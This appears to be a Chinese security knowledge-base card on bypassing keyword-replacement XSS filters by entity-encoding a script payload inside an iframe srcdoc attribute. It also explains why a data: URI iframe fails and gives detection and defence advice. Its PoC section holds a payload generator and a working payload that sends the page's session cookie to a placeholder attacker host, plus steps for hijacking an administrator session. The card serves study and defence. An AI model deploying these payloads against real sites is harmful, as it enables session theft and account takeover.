---
id: web-generic-xss-srcdoc-html-entity-keyword-filter-bypass
title: '关键字替换过滤下用 HTML 实体编码构造 iframe srcdoc 载荷：同源执行读 Cookie，data: iframe 因不透明源失败'
type: scenario
domain: web
path: web/generic/xss
technique: srcdoc-html-entity-keyword-filter-bypass
tags:
- xss
- stored
- iframe
- srcdoc
- html-entity
- filter-bypass
- cookie
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V915
  verified_at: '2026-11-17T17:39:00+08:00'
  notes: '已对照原文与17张图片核对：render_tags preg_replace(script|img|svg|on|document|window)替换空串/ hacker、srcdoc数字实体payload与原文逐字符一致(脚本比对相等)、data:text/html;base64 payload与原文一致(解码后为同一script)、图16确认data: iframe控制台报Cookies are disabled inside ''data:'' URLs、图17 VPS收到srcdoc载荷带出的PHPSESSID。dedup成立：与iframe-srcdoc-user-html(无过滤直接拼srcdoc)相比本卡是关键字替换过滤下的实体编码绕过并含data:失败对照，非同一条链。PHP7.4.0/Apache2.4.38为靶机环境版本，未设affected_versions。未验证点：未复跑靶机'
url: /docs/web/generic/xss/web-generic-xss-srcdoc-html-entity-keyword-filter-bypass/
draft: false
kb_aliases:
- srcdoc 实体编码绕过
- iframe srcdoc XSS
- 关键词替换绕过 srcdoc
- data URI iframe 读不到 cookie
- srcdoc entity bypass
---

## 一句话结论

当服务端把 `script|img|svg|on|document|window` 等关键字替换成空串或别的字符串、而 `iframe` 标签本身被放行时，可以把整个 `<script>` 载荷逐字符写成 HTML 数字实体放进 `srcdoc` 属性：过滤器看不到任何关键字，浏览器解析属性值时自动解码实体，srcdoc 文档继承父页面源后执行脚本并读取同源 Cookie；同样思路的 `data:text/html;base64` iframe 会因文档处于不透明源（opaque origin）而读不到 `document.cookie`。

## 原理

- **过滤与解析的对象不同**：服务端 `preg_replace('/script|img|svg|on|document|window/i', ...)` 检查的是原始字符串；浏览器对 HTML 属性值的处理是先做字符引用（实体）解码、再作为 srcdoc 文档解析。`&#60;&#115;&#99;...` 中不含 `script`/`document` 等字面量，过滤通过；解码后得到完整的 `<script>...</script>`。
- **srcdoc 继承父源**：`iframe srcdoc="..."` 生成 `about:srcdoc` 文档，除显式 sandbox 且缺少 `allow-same-origin` 外，其 origin 与父页面相同，因此 `document.cookie` 读取的是父域 Cookie，脚本可直接外带。
- **为什么不用 `data:` URI**：`<iframe src="data:text/html;base64,...">` 加载的文档在现代浏览器中是不透明源（与父页面不同源），其中的脚本读不到父域 `document.cookie`（常为空或抛异常），所以 base64 data 方案在该场景失效；srcdoc 是绕过「关键字替换 + 需要同源」两个约束的组合解。
- **双写为何不够**：双写适用于「替换为空串」，本例替换为非空字符串（如 `hacker`），双写后关键字仍在；实体编码不依赖替换结果，是更通用的属性上下文绕过。
- **成立条件**：载荷位于 HTML 属性值上下文（srcdoc），服务端过滤发生在实体解码之前，且 iframe 未做严格 sandbox/CSP 阻断。

## 触发条件

- 用户输入进入 HTML 属性（典型为 `iframe` 的 `srcdoc`、或前端把内容赋给 `srcdoc`），中间只经过关键字黑名单/替换过滤，未做 HTML 编码或实体解码后的二次检查。
- `iframe` 未被移除，且没有 `sandbox` 或 sandbox 同时包含 `allow-scripts` 与 `allow-same-origin`。
- 敏感数据在同源 Cookie（非 HttpOnly）或页面 DOM 中；存在管理员/机器人访问该存储内容的场景。
- 页面 CSP 未完全禁止内联脚本（srcdoc 受父页面 CSP 约束）。

## 利用步骤

1. 确认过滤规则：提交普通 `<img src=x onerror=...>` 观察被替换/删除的关键字，判断是「替换为空」还是「替换为其他字符串」。
2. 若为替换为空且关键字可嵌套，可先用双写；若替换为非空字符串，改用 HTML 实体编码。
3. 把完整脚本（如 `top.location.href='//VPS:PORT/'+document.cookie`）逐字符转数字实体，放进 `<iframe srcdoc="...">`。
4. 提交/发布内容，让管理员或机器人访问触发；在 VPS/日志平台接收带 Cookie 的请求。
5. 用窃取到的会话 Cookie 替换浏览器 Cookie，刷新即可进入管理员上下文。

## PoC

生成实体编码 payload：

```python
payload = "<script>top.location.href='//VPSIP:PORT/'+document.cookie</script>"
encoded = ''.join('&#%d;' % ord(c) for c in payload)
print('<iframe srcdoc="%s"></iframe>' % encoded)
```

生成的存储内容（示意，实际为一长串数字实体）：

```html
<iframe srcdoc="&#60;&#115;&#99;&#114;&#105;&#112;&#116;&#62;&#116;&#111;&#112;&#46;&#108;&#111;&#99;&#97;&#116;&#105;&#111;&#110;&#46;&#104;&#114;&#101;&#102;&#61;&#39;&#47;&#47;&#86;&#80;&#83;&#73;&#80;&#58;&#80;&#79;&#82;&#84;&#47;&#39;&#43;&#100;&#111;&#99;&#117;&#109;&#101;&#110;&#116;&#46;&#99;&#111;&#111;&#107;&#105;&#101;&#60;&#47;&#115;&#99;&#114;&#105;&#112;&#116;&#62;"></iframe>
```

浏览器将其解码为：

```html
<script>top.location.href='//VPSIP:PORT/'+document.cookie</script>
```

并在与父页面同源的 srcdoc 文档中执行，把 Cookie 带到攻击者服务器。

对照失败的方案：

```html
<iframe src="data:text/html;base64,PHNjcmlwdD50b3AubG9jYXRpb24uaHJlZj0nLy9WUFNJUDpQT1JULycrZG9jdW1lbnQuY29va2llPC9zY3JpcHQ+"></iframe>
```

data: 文档为不透明源，`document.cookie` 读不到父域会话。

## 变体与关联

- 直接注入变体（无过滤或过滤宽松）：[[web-generic-xss-iframe-srcdoc-user-html]]。
- 通用实体/双写绕过：[[web-generic-xss-filter-bypass-encoding-obfuscation]]；实体解码顺序与多上下文细节：[[web-generic-xss-decode-order-html-url-js-svg-entity]]。
- 变体（属性 JS 上下文）：实体在 `href="javascript:..."`、事件属性中同样会被解码，可参考 [[web-generic-xss-apos-entity-attribute-js-breakout]]。
- 变体（sandbox 缺失）：若 iframe 带 `sandbox` 但含 `allow-scripts allow-same-origin`，等同无隔离；此时也可用 srcdoc + `window.parent.document` 操作父页。
- 边界：服务端先解码实体再做关键字检查时不成立；CSP 禁止内联脚本、iframe sandbox 不同源时读取 Cookie 失败。

## 检测与防御

- 检测：关注 `srcdoc=` 属性中出现大量 `&#\d+;` 数字实体的内容；对输入先做 HTML 实体解码再跑关键字过滤与 XSS 检测；代码审计检查前端 `iframe.srcdoc = userInput` 赋值。
- 防御：按输出上下文编码（属性值 HTML 实体编码 + 禁止不可信内容进入 srcdoc）；使用白名单净化库（DOMPurify）并禁止 iframe/srcdoc；对 iframe 加严格 `sandbox`（不含 `allow-same-origin`）。
- 加固：敏感 Cookie 设置 `HttpOnly`、`SameSite`；CSP 限制 `frame-src`/`script-src`；管理员操作二次校验，降低会话劫持后的直接危害。
